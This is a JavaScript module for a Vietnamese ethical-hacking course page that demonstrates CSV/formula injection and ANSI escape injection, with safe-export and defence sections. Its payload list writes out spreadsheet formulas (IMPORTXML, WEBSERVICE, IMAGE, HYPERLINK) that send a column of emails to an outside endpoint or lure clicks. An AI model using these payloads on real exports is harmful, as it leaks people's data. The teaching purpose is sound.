/* Lab demo: CSV / Formula Injection (chỉ khóa Ethical Hacking).
   Kịch bản: hocvien.demo nhập payload công thức vào form "Gửi phản hồi"; admin quản trị form, tải CSV rồi mở bằng
   Google Sheets/Drive. Ô bắt đầu bằng = + - @ bị hiểu là công thức nên gọi ra ngoài (Beeceptor) -> lộ dữ liệu.
   Trang có sẵn bản xuất ĐÃ LÀM SẠCH và phần "Cách phòng" để dạy phòng chống. Mọi thứ là mô phỏng có kiểm soát. */
(function () {
  const { ICONS, VIEWS, ACT, esc, toast, ic, render, api } = window.CE;
  ICONS.flask = '<path d="M9 3h6M10 3v6l-5.5 9.5A2 2 0 0 0 6.2 21h11.6a2 2 0 0 0 1.7-3L14 9V3"/><path d="M7.5 15h9"/>';
  ICONS.copy = '<rect x="9" y="9" width="11" height="11" rx="2"/><path d="M5 15V5a2 2 0 0 1 2-2h10"/>';
  ICONS.warn2 = '<path d="M12 9v4M12 17h.01M10.3 3.9 1.8 18a2 2 0 0 0 1.7 3h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0z"/>';

  let DM = null, forCid = '', loading = false;
  const DEMO_COURSE = 'ethical-hacking';
  const ago = t => { const s = (Date.now() - t) / 1000; return s < 90 ? 'Vừa xong' : s < 3600 ? Math.round(s / 60) + ' phút trước' : s < 86400 ? Math.round(s / 3600) + ' giờ trước' : new Date(t).toLocaleString('vi-VN'); };

  function load(cid) {
    loading = true;
    api('demo?course=' + encodeURIComponent(cid)).then(d => { DM = d; forCid = cid; })
      .catch(e => { DM = { items: [], bee: '', err: e.message }; forCid = cid; })
      .finally(() => { loading = false; render(); });
  }

  // Mẫu payload, điền sẵn URL Beeceptor (hoặc chỗ trống nếu chưa đặt).
  function payloads(bee) {
    const u = bee || 'https://TEN-CUA-BAN.free.beeceptor.com';
    return [
      ['Beacon — DÁN vào 1 ô Google Sheet, gọi về NGAY (proxy Google, thường không hỏi quyền)', `=IMAGE("${u}/pixel.png?u=hocvien.demo")`],
      ['Google Sheets — lấy cắp CẢ cột Email (bấm "Cho phép truy cập" 1 lần)', `=IMPORTXML(CONCAT("${u}/leak?emails=",JOIN(";",C2:C50)),"//a")`],
      ['Excel desktop / LibreOffice — lấy cắp CẢ cột Email khi mở file export', `=WEBSERVICE("${u}/leak?emails="&TEXTJOIN(";",TRUE,C2:C50))`],
      ['Dụ người dùng bấm link (mọi bảng tính, social engineering)', `=HYPERLINK("${u}/clicked?u=hocvien.demo";"Báo lỗi: bấm vào đây")`]
    ];
  }

  VIEWS['live-demo'] = () => {
    document.title = 'Live demo: CSV Injection · cyberEdu';
    const c = window.CE.curCourse();
    const head = sub => `<div class="page"><div class="page-head"><div><h1>Live demo: CSV / Formula Injection</h1><p class="sub">${sub}</p></div></div>`;
    if (!c || c.id !== DEMO_COURSE) return head('Lab này chỉ có ở khóa Ethical Hacking.') + '<div class="card empty">Hãy chọn khóa <strong>Ethical Hacking</strong> để mở lab.</div></div>';
    if (DM === null || forCid !== c.id) { if (!loading) load(c.id); return head('Đang tải lab…') + '<div class="card empty">Đang tải…</div></div>'; }
    if (DM.err) return head('Lab demo') + `<div class="card empty">${esc(DM.err)}</div></div>`;

    const items = DM.items.slice().reverse(), bee = DM.bee || '';
    const q = 'course=' + encodeURIComponent(c.id);
    const pls = payloads(bee);

    const form = `<section class="card stack">
      <div class="card-h" style="margin:0"><div><h2>Gửi phản hồi</h2><p class="xs muted">Vai <strong>hocvien.demo</strong> (kẻ tấn công): thử nhập một payload công thức vào ô Nội dung.</p></div></div>
      <label class="field">Họ tên<input id="dm-name" maxlength="100" placeholder="Nguyễn Văn A"></label>
      <div class="grid g2" style="gap:12px"><label class="field">Email<input id="dm-email" maxlength="120" placeholder="a@example.com"></label>
      <label class="field">Người gửi<input value="${esc((window.CE.ME || {}).username || '')}" disabled></label></div>
      <label class="field">Nội dung<textarea id="dm-msg" rows="3" maxlength="1000" placeholder="Góp ý… hoặc dán payload để thử"></textarea></label>
      <div><button class="btn" data-act="dmsend">${ic('flag')}Gửi phản hồi</button></div></section>`;

    const plBox = `<section class="card stack">
      <div class="card-h" style="margin:0"><div><h2>Payload mẫu</h2><p class="xs muted">Dán vào ô Nội dung ở form bên. URL Beeceptor được điền sẵn bên dưới.</p></div></div>
      <label class="field">URL Beeceptor (endpoint của bạn)<div class="row" style="flex-wrap:nowrap;gap:8px"><input id="dm-bee" value="${esc(bee)}" placeholder="https://ten-cua-ban.free.beeceptor.com" style="flex:1"><button class="btn ghost" data-act="dmbee">Lưu</button></div><span class="hint">Tạo endpoint miễn phí ở beeceptor.com rồi dán vào đây để cả lớp dùng chung.</span></label>
      ${pls.map(([t, p]) => `<div class="dm-pl"><div class="xs muted">${esc(t)}</div><div class="row" style="flex-wrap:nowrap;gap:8px;align-items:stretch"><code class="dm-code">${esc(p)}</code><button class="btn ghost sm" data-act="dmcopy" data-v="${esc(p)}" title="Sao chép">${ic('copy')}</button></div></div>`).join('')}</section>`;

    const rows = items.map(s => `<tr><td class="xs muted nowrap">${ago(s.t)}</td><td>${esc(s.name) || '<span class="muted">—</span>'}</td><td class="xs">${esc(s.email)}</td>
      <td class="dm-msg"><code>${esc(s.msg)}</code></td><td class="xs muted">${esc(s.by)}</td>
      <td class="r"><button class="icon-btn" data-act="dmdel" data-id="${s.id}" aria-label="Xóa">${ic('x')}</button></td></tr>`).join('');
    const table = `<section class="card flush">
      <div class="card-h" style="padding:16px 20px 0"><div><h2>Quản trị phản hồi</h2><p class="xs muted">Vai <strong>admin</strong> (quản trị): xem phản hồi rồi xuất CSV để mở bằng Google Sheets/Drive.</p></div><span class="pill num">${items.length}</span></div>
      <div class="dm-bar">
        <a class="btn danger" href="api/demo.csv?${q}&safe=0" download>${ic('down')}Tải CSV (chưa lọc)</a>
        <a class="btn" href="api/demo.csv?${q}&safe=1" download>${ic('down')}Tải CSV (đã làm sạch)</a>
        <span class="grow"></span>
        <button class="btn ghost" data-act="dmclear">Xóa tất cả</button></div>
      ${items.length ? `<div class="tbl-wrap"><table class="dm-tbl"><thead><tr><th>Thời gian</th><th>Họ tên</th><th>Email</th><th>Nội dung</th><th>Người gửi</th><th></th></tr></thead><tbody>${rows}</tbody></table></div>`
        : '<div class="empty">Chưa có phản hồi nào. Gửi thử ở form bên trái.</div>'}</section>`;

    const warn = `<section class="card dm-note"><div class="row" style="gap:10px;align-items:flex-start"><span class="dm-note-ic">${ic('warn2')}</span>
      <div><strong>Lab mô phỏng có kiểm soát — chỉ để học.</strong><p class="small muted" style="margin:4px 0 0">Minh họa lỗ hổng <em>CSV/Formula Injection</em> (CWE-1236). Dữ liệu là của tài khoản thử; máy chủ không gọi Beeceptor — việc gọi ra ngoài chỉ xảy ra trong bảng tính của người mở file. Payload chỉ trỏ về endpoint Beeceptor của chính bạn.</p></div></div></section>`;

    const steps = `<section class="card stack"><div class="card-h" style="margin:0"><h2>Cách chạy demo (chọn 1 cách)</h2></div>
      <p class="xs muted" style="margin:0">Bảng tính hiện đại giữ công thức nhập từ CSV ở dạng <em>text</em>, nên để thấy nó NỔ hãy làm theo một trong hai cách dưới — cả hai đều chạy được.</p>
      <p class="small" style="margin:10px 0 2px"><strong>Cách A — Google Sheets (nhanh, dễ chiếu lên lớp):</strong></p>
      <ol class="small" style="margin:0;padding-left:20px;line-height:1.8">
        <li>admin đặt URL Beeceptor ở ô bên (bấm <em>Lưu</em>), rồi mở file export bằng Google Sheets (dữ liệu email nằm ở cột C; các ô payload bị Sheets giữ dạng text).</li>
        <li>Để thấy tác hại, <strong>dán payload vào 1 ô trống</strong> rồi Enter → bấm banner <em>"Cho phép truy cập"</em> một lần.</li>
        <li><code>=IMAGE(...)</code> chỉ là beacon (gọi về từ IP Google). <code>=IMPORTXML(CONCAT("…",JOIN(";",C2:C50)),"//a")</code> → gửi kèm <strong>cả cột Email</strong> ra Beeceptor.</li>
      </ol>
      <p class="small" style="margin:10px 0 2px"><strong>Cách B — LibreOffice Calc (giống mở file tải về):</strong></p>
      <ol class="small" style="margin:0;padding-left:20px;line-height:1.8">
        <li>admin bấm <em>Tải CSV (chưa lọc)</em>.</li>
        <li>Mở file bằng LibreOffice → hộp <em>Text Import</em> → <strong>TICK ô "Evaluate formulas"</strong> → OK. (Không tick ô này là lý do hay gặp "không chạy".)</li>
        <li>Nếu hỏi <em>Update links</em> → chọn <strong>Allow/Yes</strong> → <code>=WEBSERVICE(...)</code> gọi về Beeceptor.</li>
        <li><strong>"Các row" lấy từ đâu?</strong> Chính là các dòng trong file export (email/tên mọi người đã gửi form). Payload <code>TEXTJOIN(";",TRUE,C2:C50)</code> gộp <strong>cả cột Email</strong> rồi gửi ra ngoài → một dòng độc đánh cắp dữ liệu của tất cả dòng khác. (Cột trong file: B=Họ tên, C=Email, D=Nội dung.)</li>
      </ol>
      <p class="xs muted" style="margin:10px 0 0">So sánh: <em>Tải CSV (đã làm sạch)</em> → payload có <code>'</code> đứng đầu, thành text, im lặng. Lưu ý: Google Sheets không có hàm <code>WEBSERVICE</code>; Excel Online và Excel for Mac bản cũ cũng không — chỉ Excel Windows desktop hoặc LibreOffice chạy <code>WEBSERVICE</code>.</p></section>`;

    const defense = `<section class="card stack dm-def"><div class="card-h" style="margin:0"><h2>Cách phòng chống</h2></div>
      <ul class="small" style="margin:0;padding-left:20px;line-height:1.9">
        <li>Khi xuất CSV/Excel, nếu ô bắt đầu bằng <code>=</code> <code>+</code> <code>-</code> <code>@</code> (hoặc tab/CR) thì thêm dấu nháy đơn <code>'</code> ở đầu (xem bản "đã làm sạch").</li>
        <li>Hoặc bọc giá trị trong một cột khác / dùng định dạng text; không để người dùng chèn công thức vào dữ liệu xuất ra.</li>
        <li>Người dùng cuối: cảnh giác hộp thoại "Cho phép truy cập dữ liệu ngoài" khi mở bảng tính lạ.</li>
        <li>Phần mềm cũng có phòng thủ sẵn: Google Sheets giữ <code>IMPORT*</code>/<code>IMAGE</code> từ CSV ở dạng text và hỏi "Cho phép truy cập"; Excel cảnh báo trước khi chạy <code>WEBSERVICE</code>/DDE. Nhưng đừng phụ thuộc vào đó — vẫn phải lọc khi xuất.</li>
        <li>Tham chiếu: OWASP "CSV Injection", CWE-1236 (Formula Injection).</li>
      </ul></section>`;

    const psCmd = 'Get-Content .\\phan-hoi-ansi-escape.csv';
    const ansi = `<section class="card stack">
      <div class="card-h" style="margin:0"><div><h2>Biến thể: ANSI escape injection (đọc bằng terminal)</h2>
      <p class="xs muted">Nếu admin đọc CSV bằng <strong>terminal</strong> thay vì bảng tính, một ô chứa escape sequence có thể chiếm quyền điều khiển terminal: đổi tiêu đề cửa sổ, màu sắc, xóa màn hình…</p></div></div>
      <div class="dm-bar"><a class="btn danger" href="api/demo-esc.csv?${q}" download>${ic('down')}Tải CSV có escape sequence</a></div>
      <p class="small" style="margin:0">Tải file rồi đọc bằng <strong>PowerShell</strong> (Windows Terminal hiển thị ANSI):</p>
      <div class="dm-pl"><div class="row" style="flex-wrap:nowrap;gap:8px;align-items:stretch"><code class="dm-code">${esc(psCmd)}</code><button class="btn ghost sm" data-act="dmcopy" data-v="${esc(psCmd)}" title="Sao chép">${ic('copy')}</button></div></div>
      <p class="xs muted" style="margin:0">Hoặc <code>type .\\phan-hoi-ansi-escape.csv</code>. Khi in ra, chuỗi OSC trong file đổi <strong>tiêu đề terminal thành "cyberEdu Lab"</strong> và in một dòng đỏ — đó là escape sequence kẻ tấn công nhét vào dữ liệu.</p>
      <p class="xs muted" style="margin:0"><strong>Phòng chống:</strong> đừng <code>cat</code>/<code>Get-Content</code> dữ liệu không tin cậy; mở bằng trình soạn thảo, hoặc lọc ký tự điều khiển (bỏ <code>\\x1b</code> và byte &lt; 0x20). Tham chiếu CWE-150 (Improper Neutralization of Escape Sequences).</p></section>`;

    return head('Minh họa CSV/Formula Injection: payload trong form rò dữ liệu qua Beeceptor khi admin mở CSV bằng Excel/LibreOffice (và Google Sheets khi bấm "Cho phép truy cập"). Kèm biến thể ANSI escape khi đọc bằng terminal, bản xuất an toàn và cách phòng.')
      + warn
      + `<div class="cls-grid">${form}${plBox}</div>`
      + table
      + `<div class="cls-grid">${steps}${defense}</div>`
      + ansi
      + '</div>';
  };

  function val(id) { const el = document.getElementById(id); return el ? el.value : ''; }

  Object.assign(ACT, {
    async dmsend() {
      const c = window.CE.curCourse(); if (!c) return;
      try { await api('demo', { course: c.id, action: 'add', name: val('dm-name'), email: val('dm-email'), msg: val('dm-msg') });
        toast('Đã gửi phản hồi.'); load(c.id); } catch (e) { toast(e.message); }
    },
    async dmbee() {
      const c = window.CE.curCourse(); if (!c) return;
      try { const r = await api('demo', { course: c.id, action: 'config', bee: val('dm-bee') }); DM.bee = r.bee; toast('Đã lưu URL Beeceptor.'); render(); } catch (e) { toast(e.message); }
    },
    async dmdel(el) {
      const c = window.CE.curCourse(); if (!c) return;
      try { await api('demo', { course: c.id, action: 'delete', id: el.dataset.id }); load(c.id); } catch (e) { toast(e.message); }
    },
    async dmclear() {
      const c = window.CE.curCourse(); if (!c) return;
      if (!confirm('Xóa toàn bộ phản hồi trong lab?')) return;
      try { await api('demo', { course: c.id, action: 'clear' }); load(c.id); } catch (e) { toast(e.message); }
    },
    dmcopy(el) {
      const v = el.dataset.v || '';
      const done = () => toast('Đã sao chép payload.');
      if (navigator.clipboard && navigator.clipboard.writeText) navigator.clipboard.writeText(v).then(done).catch(() => fallbackCopy(v, done));
      else fallbackCopy(v, done);
    }
  });
  function fallbackCopy(v, done) { const t = document.createElement('textarea'); t.value = v; document.body.appendChild(t); t.select(); try { document.execCommand('copy'); done(); } catch (e) {} t.remove(); }
})();
